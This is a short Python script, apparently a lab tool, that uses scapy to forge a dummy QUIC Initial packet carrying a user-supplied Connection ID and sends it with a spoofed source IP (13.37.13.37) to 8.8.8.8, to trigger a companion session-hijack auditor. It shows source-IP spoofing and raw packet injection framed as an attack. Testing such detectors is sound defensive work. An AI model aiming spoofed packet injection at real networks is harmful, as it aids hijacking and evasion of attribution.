from scapy.all import IP, UDP, send, Raw
import binascii

print("--- QUIC Session Hijacking Simulator ---")
# 1. Get the target CID from the user
target_cid_hex = input("Enter an active Connection ID from your auditor (e.g., c7e3f6ca): ").strip()

try:
    # Convert the hex string into raw bytes
    dcid_bytes = binascii.unhexlify(target_cid_hex)
    dcid_len = len(dcid_bytes)
except Exception as e:
    print(f"Error parsing CID: {e}. Make sure it is a valid hex string.")
    exit()

# 2. Craft a dummy QUIC Initial Packet (Long Header)
# Byte 0: 0xC0 (Long Header indicator)
# Bytes 1-4: 0x00000001 (Version 1)
# Byte 5: Length of the Destination Connection ID
# Bytes 6+: The actual Destination Connection ID
# Next Byte: 0x00 (Source Connection ID length = 0)
quic_payload = b'\xc0\x00\x00\x00\x01' + bytes([dcid_len]) + dcid_bytes + b'\x00'

# 3. Build the spoofed IP and UDP layers
spoofed_ip = "13.37.13.37" # The "Attacker" IP
target_ip = "8.8.8.8"      # We send it out to the internet so it crosses your Wi-Fi interface

print(f"\n[*] Forging QUIC packet with spoofed Source IP: {spoofed_ip}")
packet = IP(src=spoofed_ip, dst=target_ip) / UDP(sport=1337, dport=443) / Raw(load=quic_payload)

# 4. Inject the packet directly into the network stack
print("[*] Firing payload...")
# Send 3 copies just to ensure it isn't dropped by local buffer noise
send(packet, count=3, verbose=True, iface="Wi-Fi")

print("\n[+] Attack complete! Check your auditor terminal.")